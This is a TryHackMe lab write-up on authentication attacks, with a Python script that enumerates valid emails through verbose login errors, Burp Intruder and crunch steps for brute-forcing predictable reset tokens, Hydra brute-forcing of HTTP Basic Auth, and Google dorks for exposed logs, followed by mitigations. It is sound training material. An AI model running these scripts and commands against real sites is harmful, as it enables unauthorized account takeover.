# TryHackMe — Enumeration & Brute Force

Writeup and lab notes covering authentication enumeration, verbose errors, predictable reset tokens, HTTP Basic Authentication brute-forcing (Burp Suite & Hydra), Wayback URLs, and Google Dorks.

---

## 1. Lab Setup (OpenVPN & `/etc/hosts`)

1. Connect to the TryHackMe network from Kali using OpenVPN:
   ```bash
   sudo openvpn <your-config>.ovpn
   ```
   Wait for `Initialization Sequence Completed`.
2. Map the target machine IP to `enum.thm` in `/etc/hosts`:
   ```bash
   echo "10.145.142.241    enum.thm" | sudo tee -a /etc/hosts
   ```
3. Verify connectivity and wait ~3 minutes for the web services to finish booting before visiting `http://enum.thm`.

---

## 2. Authentication Enumeration & Verbose Errors

**Concept:**
Authentication enumeration inspects registration pages, password-reset flows, password policies (e.g., regex validation errors), and login forms to identify valid usernames/emails before launching targeted brute-force attacks.

> [!NOTE]
> **Room Question**
>
> **What type of error messages can unintentionally provide attackers with confirmation of valid usernames?**
> `Verbose errors`

### Lab: Verbose Login (`http://enum.thm/labs/verbose_login/`)

- Submitting an unregistered email returns: `"Email does not exist."`
- Submitting a registered email with a wrong password returns: `"Invalid password"`

#### Automation (`script.py`)
Using `usernames_gmail.com.txt` from [nyxgeek/username-lists](https://github.com/nyxgeek/username-lists/blob/master/usernames-top100/usernames_gmail.com.txt) against `http://enum.thm/labs/verbose_login/functions.php`:

```python
import requests
import sys

def check_email(email):
    url = 'http://enum.thm/labs/verbose_login/functions.php'
    headers = {
        'Host': 'enum.thm',
        'User-Agent': 'Mozilla/5.0 (X11; Linux aarch64; rv:102.0) Gecko/20100101 Firefox/102.0',
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'Accept-Language': 'en-US,en;q=0.5',
        'Accept-Encoding': 'gzip, deflate',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'X-Requested-With': 'XMLHttpRequest',
        'Origin': 'http://enum.thm',
        'Connection': 'close',
        'Referer': 'http://enum.thm/labs/verbose_login/',
    }
    data = {
        'username': email,
        'password': 'password',
        'function': 'login'
    }
    response = requests.post(url, headers=headers, data=data)
    return response.json()

def enumerate_emails(email_file):
    valid_emails = []
    invalid_error = "Email does not exist"
    with open(email_file, 'r') as file:
        emails = file.readlines()
    for email in emails:
        email = email.strip()
        if email:
            response_json = check_email(email)
            if response_json['status'] == 'error' and invalid_error in response_json['message']:
                print(f"[INVALID] {email}")
            else:
                print(f"[VALID] {email}")
                valid_emails.append(email)
    return valid_emails

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: python3 script.py <email_list_file>")
        sys.exit(1)
    email_file = sys.argv[1]
    valid_emails = enumerate_emails(email_file)
    print("\nValid emails found:")
    for valid_email in valid_emails:
        print(valid_email)
```

- **Valid email discovered:** `canderson@gmail.com`

![thm-enum-brute-force-verbose-login](../assets/thm-enum-brute-force-verbose-login.png)

- **Flag:** <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{u$3r_3nUm3r4t10nNN}</code></details>

![thm-enum-brute-force-verbose-flag](../assets/thm-enum-brute-force-verbose-flag.png)

---

## 3. Exploiting Predictable Tokens

**Lab URL:** `http://enum.thm/labs/predictable_tokens/`

The backend generates a 3-digit numeric password reset token using PHP's non-cryptographic `mt_rand(100, 200)`:

```php
$token = mt_rand(100, 200);
$query = $conn->prepare("UPDATE users SET reset_token = ? WHERE email = ?");
$query->bind_param("ss", $token, $email);
$query->execute();
```

### Exploitation Steps
1. Submit `admin@admin.com` on the password reset page so the server generates and stores a token.
2. Generate the 3-digit wordlist (`100`–`200`) with `crunch`:
   ```bash
   crunch 3 3 -o otp.txt -t %%% -s 100 -e 200
   ```
3. Visit `http://enum.thm/labs/predictable_tokens/reset_password.php?token=123` with Burp Proxy intercept enabled and send the request to **Intruder**.
4. Set the payload position on the `token` parameter (`?token=§123§`), load `otp.txt`, and start the Sniper attack.
5. Sort by **Length**:
   - Invalid tokens returned length `1068`.
   - **Token `170`** returned length **`1127`** with the new password **`kxRG51Xa`** for `admin@admin.com`.

![thm-enum-brute-force-predictable-token-intruder](../assets/thm-enum-brute-force-predictable-token-intruder.jpg)

6. Log in as `admin@admin.com` with `kxRG51Xa`.

> [!TIP]
> **Burp Intruder Pitfall**
>
> Make sure the raw HTTP request in **Positions** ends with a **blank line** after the last header; otherwise Burp warns *"The basic request does not contain a blank line, and so is not a valid HTTP request."*

- **Flag:** <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{50_pr3d1ct4BL333!!}</code></details>

![thm-enum-brute-force-predictable-token-flag](../assets/thm-enum-brute-force-predictable-token-flag.png)

---

## 4. Basic Authentication (`http://enum.thm/labs/basic_auth/`)

HTTP Basic Authentication (RFC 7617) sends credentials in the `Authorization` header as Base64-encoded `username:password`:
```http
Authorization: Basic <base64(username:password)>
```
Because Base64 is encoding (not encryption), over plain HTTP credentials are trivially readable and susceptible to brute-force attacks.

### Method 1: Burp Suite Intruder
1. Visit `http://enum.thm/labs/basic_auth/`, enter dummy credentials in the browser prompt, and capture the request in Burp Proxy → **Send to Intruder**.
2. In **Positions**, decode the Base64 value in `Authorization: Basic ...` and mark it as the payload position (`§...§`).
3. Ensure there is a **blank line** at the bottom of the request (missing it causes `408 Request Timeout`).
4. In **Payloads**:
   - **Payload type:** Simple list → load `500-worst-passwords.txt`.
   - **Payload processing:**
     1. `Add Prefix`: `admin:`
     2. `Base64-encode`
   - **Payload encoding:** Remove `=` from `URL-encode these characters` so Base64 padding isn't converted to `%3D`.
5. Run the attack and look for status **`200 OK`**:
   - Request #88 (`YWRtaW46eWVsbG93` → `admin:yellow`) returned `200 OK`.

![thm-enum-brute-force-basic-auth-intruder](../assets/thm-enum-brute-force-basic-auth-intruder.jpg)

### Method 2: Hydra (Fast CLI Alternative)
```bash
hydra -l admin -P /home/kali/Downloads/enumeradionbruteforce/500-worst-passwords.txt enum.thm http-get /labs/basic_auth/
```
Output:
```text
[80][http-get] host: enum.thm   login: admin   password: yellow
1 of 1 target successfully completed, 1 valid password found
```

![thm-enum-brute-force-hydra-basic-auth](../assets/thm-enum-brute-force-hydra-basic-auth.png)

- **Credentials:** `admin` / `yellow`
- **Flag:** <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{b4$$1C_AuTTHHH}</code></details>

![thm-enum-brute-force-basic-auth-flag](../assets/thm-enum-brute-force-basic-auth-flag.png)

---

## 5. Wayback URLs & Google Dorks

### Wayback URLs
The Internet Archive ([archive.org/web](https://archive.org/web/)) can reveal old endpoints, backup files, and forgotten directories. `waybackurls` dumps archived URLs for a domain:
```bash
git clone https://github.com/tomnomnom/waybackurls
cd waybackurls
sudo apt install golang-go -y
go build
./waybackurls tryhackme.com
```

### Google Dorks
Targeted search operators for finding exposed panels, logs, and backups:
- **Admin panels:** `site:example.com inurl:admin`
- **Log files with passwords:** `filetype:log "password" site:example.com`
- **Backup directory listings:** `intitle:"index of" "backup" site:example.com`

---

## 6. Key Takeaways & Mitigations

- **Avoid verbose errors:** Return generic messages (e.g., *"Invalid credentials"* or *"If that email exists, a reset link has been sent"*).
- **Use cryptographically secure tokens:** Replace predictable RNGs like `mt_rand()` with CSPRNGs (e.g., `bin2hex(random_bytes(32))`), enforce short expiration times, and add rate limiting.
- **Protect Basic Auth:** Always wrap Basic Authentication in HTTPS/TLS, enforce strong passwords, and apply rate limiting or account lockout.

---

## 7. Room Feedback & Practice Notes

### Predictable Reset Tokens
- **Flow:** Trigger reset for target account (`admin@admin.com`) → Probe numeric reset token value → Authenticate and reach dashboard.
- **Takeaway:** Demonstrates exploitation of predictable reset tokens (`mt_rand()`), a common authentication weakness.

### Verbose Error Enumeration
- **Flow:** Build enumeration script → Submit login requests across candidates → Identify valid account from differing error responses.
- **Takeaway:** Verbose error messages leak account validity, narrowing the attack surface before password attacks.

### Hydra Endpoint & Module Verification
- **Flow:** Confirm protected endpoint path first → Select correct Hydra HTTP module (`http-get` vs `http-post-form`) → Validate a single request before the full run.
- **Takeaway:** Targeting the wrong path or module wastes requests and generates noisy telemetry (`401`/`404`) that can trigger detection.

### Next Practice Focus
- Practice numeric token brute-forcing with **Burp Intruder** using payload lists and response-length sorting to spot valid tokens quickly.